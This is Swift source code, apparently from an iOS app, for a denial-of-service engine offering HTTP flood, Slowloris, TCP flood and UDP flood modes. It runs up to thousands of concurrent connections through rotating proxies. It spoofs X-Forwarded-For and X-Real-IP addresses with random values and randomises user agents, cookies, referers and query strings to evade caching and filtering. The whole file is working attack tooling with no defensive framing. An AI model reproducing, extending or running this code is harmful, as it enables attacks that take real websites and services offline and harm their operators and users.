    func snapshot() -> (sent: Int, ok: Int, fail: Int, bytes: Int, errors: [DDoSErrorKind: Int]) {
        cLock.lock(); defer { cLock.unlock() }
        return (sentC, okC, failC, bytesC, errorsC)
    }

    func record(_ log: LogEntry, ok: Bool, bytes: Int, ms: Int, err: DDoSErrorKind?) {
        cLock.lock()
        let skip = stopFlag
        var triggerStop = false
        if !skip {
            sentC += 1
            if ok { okC += 1; consecutive = 0 }
            else {
                failC += 1; consecutive += 1
                if autoStopThreshold > 0, consecutive >= autoStopThreshold { triggerStop = true }
            }
            bytesC += bytes
            if let err { errorsC[err, default: 0] += 1 }
            recentTotal += 1
            if ok { recentOK += 1 }
            if autoRecovery, recentTotal >= 1000 {
                let rate = Double(recentOK) / Double(recentTotal)
                if rate >= 0.95 { triggerStop = true }
                recentOK = 0; recentTotal = 0
            }
        }
        cLock.unlock()
        latency.add(ms)
        if !skip { logRing.append(log) }
        if triggerStop { onStop() }
    }
}

// MARK: - Engine

@MainActor
final class DDoSEngine: ObservableObject {
    @Published private(set) var stats = DDoSStats()
    @Published private(set) var running = false
    @Published private(set) var errors: [DDoSErrorKind: Int] = [:]
    @Published private(set) var logs: [LogEntry] = []
    @Published private(set) var series: [(Date, Double, Double)] = []
    @Published private(set) var slowlorisActive: Int = 0
    @Published private(set) var warmupPhase: Bool = false
    @Published private(set) var activeConnections: Int = 0

    private var workers: [Task<Void, Never>] = []
    private var ticker: Task<Void, Never>?
    private weak var store: ProxyStore?
    private var ctx: AttackContext?
    private var logRing = LogRing(cap: 300)
    private var latency = LatencyWindow(cap: 1000)
    private var timeSeries = TimeSeries(cap: 180)
    private var publishLogs = false
    private var slowloris: SlowlorisEngine?
    private var mode: AttackMode = .httpFlood
    private var primaryTarget = ""
    private var startedAt = Date()
    private var idlePrev = false
    private var tcpEngine: TCPFloodEngine?
    private var udpEngine: UDPFloodEngine?

    func attach(store: ProxyStore) { self.store = store }
    func setPublishLogs(_ v: Bool) { publishLogs = v; if v { logs = logRing.snapshot() } }
    func clearLogs() { logRing.clear(); logs = [] }

    struct Options {
        var mode: AttackMode = .httpFlood
        var targets: [URL]
        var method: String
        var headers: [String: String]
        var body: Data?
        var concurrency: Int
        var duration: TimeInterval
        var warmupSeconds: Double = 0
        var randomizePath: Bool = true
        var adaptiveConcurrency: Bool = true
        var rateLimitRPS: Double = 0
        var autoStopAfterFailures: Int = 0
        var autoRecovery: Bool = false
        var rotateMethods: [String] = []
        var randomizeHeaderValues: Bool = true
        var skipBody: Bool = true
        var retryMax: Int = 2
        var pathWordlist: [String] = []
        var slowlorisCount: Int = 200
        var slowlorisKeepAlive: TimeInterval = 10
        var tcpPort: UInt16 = 80
        var tcpPayloadSize: Int = 64
        var udpPort: UInt16 = 53
        var udpPayloadSize: Int = 512
        var udpPPS: Double = 0
    }

    func start(options o: Options) {
        guard !running else { return }
        guard !o.targets.isEmpty else { return }
        if let b = o.body, b.count > 1_048_576 { return }

        running = true
        mode = o.mode
        primaryTarget = o.targets.first?.absoluteString ?? "?"
        startedAt = Date()
        logs = []; logRing.clear(); latency.clear(); timeSeries.clear()
        series = []; errors = [:]
        stats = DDoSStats(startedAt: Date())
        warmupPhase = o.warmupSeconds > 0
        idlePrev = UIApplication.shared.isIdleTimerDisabled
        UIApplication.shared.isIdleTimerDisabled = true

        switch o.mode {
        case .slowloris:
            startSlowloris(o: o)
        case .tcpFlood:
            startTCP(o: o)
        case .udpFlood:
            startUDP(o: o)
        case .httpFlood:
            startFlood(o: o)
        }

        ticker = Task { [weak self] in
            guard let self else { return }
            let deadline = Date().addingTimeInterval(Swift.min(Swift.max(o.duration, 1.0), 3600.0))
            while Date() < deadline {
                try? await Task.sleep(nanoseconds: 500_000_000)
                if Task.isCancelled { break }
                await MainActor.run { self.tick() }
                let alive = await self.running
                if !alive { break }
            }
            await MainActor.run { self.finish() }
        }
    }

    private func startFlood(o: Options) {
        let limiter = ConcurrencyLimiter(initial: Swift.max(1, o.concurrency),
                                         maxTarget: 2048)
        if o.warmupSeconds > 0 { limiter.setTarget(1) }
        let bucket = o.rateLimitRPS > 0 ? TokenBucket(rate: o.rateLimitRPS) : nil
        let sc = SessionCache(cap: 512)
        let deadline = Date().addingTimeInterval(Swift.min(Swift.max(o.duration, 1.0), 3600.0))
        let warmupUntil = Date().addingTimeInterval(Swift.max(0.0, o.warmupSeconds))

        for t in o.targets { preResolve(t.host ?? "") }

        let cfg = URLSessionConfiguration.ephemeral
        cfg.timeoutIntervalForRequest = 12
        cfg.timeoutIntervalForResource = 20
        cfg.requestCachePolicy = .reloadIgnoringLocalCacheData
        cfg.httpShouldSetCookies = false
        cfg.httpCookieAcceptPolicy = .never
        cfg.waitsForConnectivity = false
        cfg.httpMaximumConnectionsPerHost = 512
        cfg.httpShouldUsePipelining = true
        cfg.httpAdditionalHeaders = o.headers
        cfg.tlsMinimumSupportedProtocolVersion = .TLSv12

        let pool = store?.pool ?? ProxyPool()
        let paths = o.pathWordlist.isEmpty ? ["/"] : o.pathWordlist
        let rMethods = o.rotateMethods.map { $0.uppercased() }

        let ctx = AttackContext(
            limiter: limiter, bucket: bucket, sessionCache: sc, pool: pool,
            baseConfig: cfg, targets: o.targets,
            paths: paths, rotateMethods: rMethods,
            randomizeHeaders: o.randomizeHeaderValues, randomizePath: o.randomizePath,
            useAdaptive: o.adaptiveConcurrency, skipBody: o.skipBody,
            retryMax: Swift.max(0, Swift.min(o.retryMax, 5)),
            autoStopThreshold: o.autoStopAfterFailures,
            autoRecovery: o.autoRecovery,
            deadline: deadline, warmupUntil: warmupUntil,
            finalConcurrency: o.concurrency,
            logRing: logRing, latency: latency,
            onStop: { [weak self] in Task { @MainActor in self?.finish() } })
        self.ctx = ctx

        let method = o.method.uppercased()
        let allowBody = !(method == "GET" || method == "HEAD")
        let bodyData = allowBody ? o.body : nil
        let headers = o.headers

        // Fan-out: dispatcher pulls limiter slot, then hands off to a detached task.
        // Worker count is independent of concurrency; limiter is the only gate.
        let dispatcherCount = Swift.max(64, Swift.min(o.concurrency * 2, 1024))
        for _ in 0..<dispatcherCount {
            let t = Task.detached(priority: .high) { [ctx] in
                await DDoSEngine.dispatcherLoop(ctx: ctx, method: method,
                                                headers: headers, body: bodyData)
            }
            workers.append(t)
        }
    }

    private func startSlowloris(o: Options) {
        guard let target = o.targets.first,
              let host = target.host else { return }
        let isTLS = target.scheme?.lowercased() == "https"
        let defaultPort = isTLS ? 443 : 80
        let rawPort = target.port ?? defaultPort
        let port: UInt16 = (rawPort >= 1 && rawPort <= 65535) ? UInt16(rawPort) : UInt16(defaultPort)
        let sl = SlowlorisEngine()
        slowloris = sl
        let deadline = Date().addingTimeInterval(Swift.min(Swift.max(o.duration, 1.0), 3600.0))
        let keep = Swift.max(1.0, o.slowlorisKeepAlive)
        sl.start(host: host, port: port,
                 count: Swift.max(1, Swift.min(o.slowlorisCount, 2000)),
                 keepAlive: keep, deadline: deadline, tls: isTLS)
    }

    private func startTCP(o: Options) {
        guard let target = o.targets.first, let host = target.host else { return }
        let engine = TCPFloodEngine()
        tcpEngine = engine
        let deadline = Date().addingTimeInterval(Swift.min(Swift.max(o.duration, 1.0), 3600.0))
        engine.start(
            host: host,
            port: o.tcpPort,
            concurrency: Swift.max(1, Swift.min(o.concurrency, 2048)),
            payloadSize: Swift.max(1, Swift.min(o.tcpPayloadSize, 65535)),
            deadline: deadline,
            limiter: nil,
            logRing: logRing,
            latency: latency,
            onRecord: { [weak self] ok, bytes, ms, err in
                Task { @MainActor in
                    self?.handleRawRecord(ok: ok, bytes: bytes, ms: ms, err: err)
                }
            })
    }

    private func startUDP(o: Options) {
        guard let target = o.targets.first, let host = target.host else { return }
        let engine = UDPFloodEngine()
        udpEngine = engine
        let deadline = Date().addingTimeInterval(Swift.min(Swift.max(o.duration, 1.0), 3600.0))
        engine.start(
            host: host,
            port: o.udpPort,
            concurrency: Swift.max(1, Swift.min(o.concurrency, 2048)),
            payloadSize: Swift.max(1, Swift.min(o.udpPayloadSize, 65000)),
            pps: o.udpPPS,
            deadline: deadline,
            logRing: logRing,
            latency: latency,
            onRecord: { [weak self] ok, bytes, ms, err in
                Task { @MainActor in
                    self?.handleRawRecord(ok: ok, bytes: bytes, ms: ms, err: err)
                }
            })
    }

    private func handleRawRecord(ok: Bool, bytes: Int, ms: Int, err: DDoSErrorKind?) {
        ctx?.record(
            LogEntry(ts: Date(), method: mode == .tcpFlood ? "TCP" : "UDP",
                     path: primaryTarget, proxy: "-", status: ok ? 200 : 0,
                     ms: ms, bytes: bytes, error: err?.rawValue, httpVersion: nil),
            ok: ok, bytes: bytes, ms: ms, err: err)
    }

    func stop() { finish() }

    private func finish() {
        guard running else { return }
        running = false
        ctx?.markStop()
        workers.forEach { $0.cancel() }
        workers.removeAll()
        ticker?.cancel(); ticker = nil
        slowloris?.stop(); slowloris = nil
        tcpEngine?.stop(); tcpEngine = nil
        udpEngine?.stop(); udpEngine = nil
        warmupPhase = false
        UIApplication.shared.isIdleTimerDisabled = idlePrev
        ctx?.sessionCache.invalidateAll()
        tick()
    }

    private func tick() {
        if let ctx {
            let snap = ctx.snapshot()
            let elapsed = Swift.max(0.001, Date().timeIntervalSince(startedAt))
            let pct = latency.snapshot()
            var n = stats
            n.sent = snap.sent; n.success = snap.ok; n.failed = snap.fail; n.bytes = snap.bytes
            n.rps = Double(snap.sent) / elapsed
            n.p50 = pct.p50; n.p95 = pct.p95; n.p99 = pct.p99
            n.avgLatencyMs = pct.avg
            n.currentConcurrency = ctx.limiter.activeCount
            stats = n
            errors = snap.errors

            let errRate = snap.sent > 0 ? Double(snap.fail) / Double(snap.sent) : 0
            timeSeries.add(rps: n.rps, errorRate: errRate)
            series = timeSeries.snapshot()

            if ctx.warmupUntil > Date() {
                warmupPhase = true
                let total = Swift.max(0.001, ctx.warmupUntil.timeIntervalSince(stats.startedAt))
                let t = Swift.max(0.0, Swift.min(1.0, Date().timeIntervalSince(stats.startedAt) / total))
                let target = Int(Double(ctx.finalConcurrency) * t)
                ctx.limiter.setTarget(Swift.max(1, target))
            } else if warmupPhase {
                warmupPhase = false
                ctx.limiter.setTarget(ctx.finalConcurrency)
            }
        }
        if let sl = slowloris {
            slowlorisActive = sl.connectionCount
            stats.currentConcurrency = sl.connectionCount
        }
        if let tcp = tcpEngine {
            activeConnections = tcp.activeCount
            stats.currentConcurrency = tcp.activeCount
        }
        if let udp = udpEngine {
            activeConnections = udp.activeCount
            stats.currentConcurrency = udp.activeCount
        }
        if publishLogs { logs = logRing.snapshot() }
    }

    func makeReport() -> Data? {
        let snap = ctx?.snapshot() ?? (0, 0, 0, 0, [:])
        let report = SessionReport(
            startedAt: startedAt, endedAt: Date(),
            target: primaryTarget,
            sent: snap.0, success: snap.1, failed: snap.2, bytes: snap.3,
            p50: stats.p50, p95: stats.p95, p99: stats.p99,
            avgRps: stats.rps,
            errors: Dictionary(uniqueKeysWithValues: snap.4.map { ($0.key.rawValue, $0.value) }))
        let enc = JSONEncoder()
        enc.outputFormatting = [.prettyPrinted, .sortedKeys]
        enc.dateEncodingStrategy = .iso8601
        return try? enc.encode(report)
    }

    private func preResolve(_ host: String) {
        guard !host.isEmpty else { return }
        DispatchQueue.global(qos: .utility).async {
            var hints = addrinfo()
            hints.ai_family = AF_UNSPEC
            hints.ai_socktype = SOCK_STREAM
            var result: UnsafeMutablePointer<addrinfo>?
            if getaddrinfo(host, nil, &hints, &result) == 0, let r = result {
                freeaddrinfo(r)
            }
        }
    }

    // MARK: Dispatcher + worker

    /// Dispatcher only acquires a limiter slot and hands off the request to a detached
    /// task. This keeps the limiter target saturated regardless of dispatcher count.
    private nonisolated static func dispatcherLoop(ctx: AttackContext,
                                                   method: String,
                                                   headers: [String: String],
                                                   body: Data?) async {
        var stickyProxy: ProxyConfig? = nil
        var stickyUses = 0
        let stickyLimit = 15

        while !Task.isCancelled && Date() < ctx.deadline {
            if let b = ctx.bucket {
                if let wait = b.waitTime() {
                    try? await Task.sleep(nanoseconds: UInt64(wait * 1_000_000_000))
                    continue
                }
            }
            guard ctx.limiter.tryAcquire() else {
                try? await Task.sleep(nanoseconds: 5_000_000)
                continue
            }

            guard let baseURL = ctx.targets.randomElement() else {
                ctx.limiter.release(); continue
            }

            if stickyProxy == nil || stickyUses >= stickyLimit {
                stickyProxy = ctx.pool.next()
                stickyUses = 0
            }
            let proxy = stickyProxy
            if let proxy { ctx.pool.markInFlight(proxy) }
            stickyUses += 1

            let key = (proxy?.display ?? "direct") + "|" + (ctx.skipBody ? "s" : "f")
            let chosenMethod: String
            if !ctx.rotateMethods.isEmpty {
                chosenMethod = ctx.rotateMethods.randomElement() ?? method
            } else { chosenMethod = method }

            var h = headers
            if h["User-Agent"] == nil { h["User-Agent"] = RandomUA.next() }
            if ctx.randomizeHeaders, let host = baseURL.host {
                h["X-Forwarded-For"] = RandomIPS.next()
                h["X-Real-IP"] = RandomIPS.next()
                h["X-Forwarded-Host"] = host
                h["Referer"] = RandomReferer.next()
                h["Accept"] = RandomAccept.next()
                h["Accept-Language"] = RandomLang.next()
                h["Sec-CH-UA"] = RandomSecCHUA.next()
                h["Sec-CH-UA-Mobile"] = "?1"
                h["Sec-CH-UA-Platform"] = "\"iOS\""
                h["DNT"] = "1"
                h["Cookie"] = RandomCookie.next()
                h["Connection"] = "keep-alive"
            }

            var comps = URLComponents(url: baseURL, resolvingAgainstBaseURL: false) ?? URLComponents()
            if comps.path.isEmpty { comps.path = "/" }
            if !ctx.paths.isEmpty, ctx.paths != ["/"], let rp = ctx.paths.randomElement() {
                comps.path = rp
            }
            if ctx.randomizePath {
                var items = comps.queryItems ?? []
                items.append(URLQueryItem(name: "r", value: String(UUID().uuidString.prefix(10))))
                comps.queryItems = items
            }
            guard let finalURL = comps.url else {
                if let proxy { ctx.pool.reportFailure(proxy, hard: false) }
                ctx.limiter.release(); continue
            }

            var req = URLRequest(url: finalURL)
            req.httpMethod = chosenMethod
            req.httpBody = body
            req.assumesHTTP3Capable = true
            req.timeoutInterval = 12
            for (k, v) in h { req.setValue(v, forHTTPHeaderField: k) }
            req.setValue("no-store", forHTTPHeaderField: "Cache-Control")

            let session = ctx.sessionCache.session(for: key) {
                let c = ctx.baseConfig.copy() as! URLSessionConfiguration
                if let proxy, let dict = proxy.connectionProxyDictionary {
                    c.connectionProxyDictionary = dict
                }
                let delegate = ProxySessionDelegate(credUser: proxy?.username,
                                                    credPass: proxy?.password,
                                                    skipBody: ctx.skipBody)
                return URLSession(configuration: c, delegate: delegate, delegateQueue: nil)
            }

            // Hand off the actual request; dispatcher immediately loops for the next slot.
            Task.detached(priority: .high) {
                await executeOne(ctx: ctx, req: req, session: session,
                                 proxy: proxy, key: key,
                                 method: chosenMethod, url: finalURL)
            }
        }
    }

    private nonisolated static func executeOne(ctx: AttackContext,
                                               req: URLRequest,
                                               session: URLSession,
                                               proxy: ProxyConfig?,
                                               key: String,
                                               method: String,
                                               url: URL) async {
        var attempt = 0
        var finalCode = 0
        var finalBytes = 0
        var finalMs = 0
        var finalErr: DDoSErrorKind?
        var finalVersion: String?
        let t0 = Date()
        var cancelled = false

        while attempt <= ctx.retryMax {
            if Task.isCancelled { cancelled = true; break }
            do {
                let result = try await DDoSEngine.execute(req: req, session: session)
                let ms = Int(Date().timeIntervalSince(t0) * 1000)
                let code = result.response?.statusCode ?? 0
                finalCode = code; finalBytes = result.bytes; finalMs = ms
                finalVersion = result.httpVersion
                if (200...399).contains(code) {
                    finalErr = nil
                    break
                } else if code == 429 {
                    finalErr = .http429
                    if attempt < ctx.retryMax {
                        try? await Task.sleep(nanoseconds: 10_000_000)
                    }
                } else if code >= 500 {
                    finalErr = .http5xx
                    if attempt < ctx.retryMax {
                        try? await Task.sleep(nanoseconds: 10_000_000)
                    }
                } else if code >= 400 {
                    finalErr = .http4xx
                    break
                } else {
                    finalErr = .other
                    break
                }
            } catch {
                if Task.isCancelled { cancelled = true; break }
                let ms = Int(Date().timeIntervalSince(t0) * 1000)
                finalMs = ms; finalCode = 0; finalBytes = 0
                finalErr = classify(error)
                if attempt < ctx.retryMax {
                    try? await Task.sleep(nanoseconds: 10_000_000)
                }
            }
            attempt += 1
        }

        ctx.limiter.release()

        if cancelled {
            if let proxy { ctx.pool.reportFailure(proxy, hard: false) }
            return
        }

        let ok = finalErr == nil && (200...399).contains(finalCode)
        if ok {
            if let proxy { ctx.pool.reportSuccess(proxy, latencyMs: finalMs) }
            if ctx.useAdaptive { ctx.limiter.report(success: true) }
        } else {
            if let proxy {
                let hard = (finalErr == .proxy || finalErr == .timeout || finalErr == .refused)
                ctx.pool.reportFailure(proxy, hard: hard)
            }
            if ctx.useAdaptive { ctx.limiter.report(success: false) }
        }
        ctx.record(LogEntry(ts: Date(), method: method,
                            path: url.path, proxy: key,
                            status: finalCode, ms: finalMs, bytes: finalBytes,
                            error: finalErr?.rawValue, httpVersion: finalVersion),
                   ok: ok, bytes: finalBytes, ms: finalMs, err: finalErr)
    }

    private nonisolated static func execute(req: URLRequest, session: URLSession)
        async throws -> (response: HTTPURLResponse?, bytes: Int, httpVersion: String?) {
        guard let delegate = session.delegate as? ProxySessionDelegate else {
            throw NSError(domain: "Engine", code: -1)
        }
        let task = session.dataTask(with: req)
        return try await withTaskCancellationHandler {
            try await withCheckedThrowingContinuation { cont in
                delegate.register(taskIdentifier: task.taskIdentifier) { resp, bytes, ver, err in
                    if let err {
                        cont.resume(throwing: err)
                    } else {
                        cont.resume(returning: (resp, bytes, ver))
                    }
                }
                task.resume()
            }
        } onCancel: {
            task.cancel()
        }
    }

    private nonisolated static func classify(_ e: Error) -> DDoSErrorKind {
        let ns = e as NSError
        if ns.domain == NSURLErrorDomain {
            switch ns.code {
            case NSURLErrorTimedOut: return .timeout
            case NSURLErrorCannotFindHost, NSURLErrorDNSLookupFailed: return .dns
            case NSURLErrorCannotConnectToHost, NSURLErrorNetworkConnectionLost: return .refused
            case NSURLErrorSecureConnectionFailed, NSURLErrorServerCertificateUntrusted: return .tls
            case NSURLErrorCancelled: return .cancelled
            default: return .other
            }
        }
        return .other
    }
}
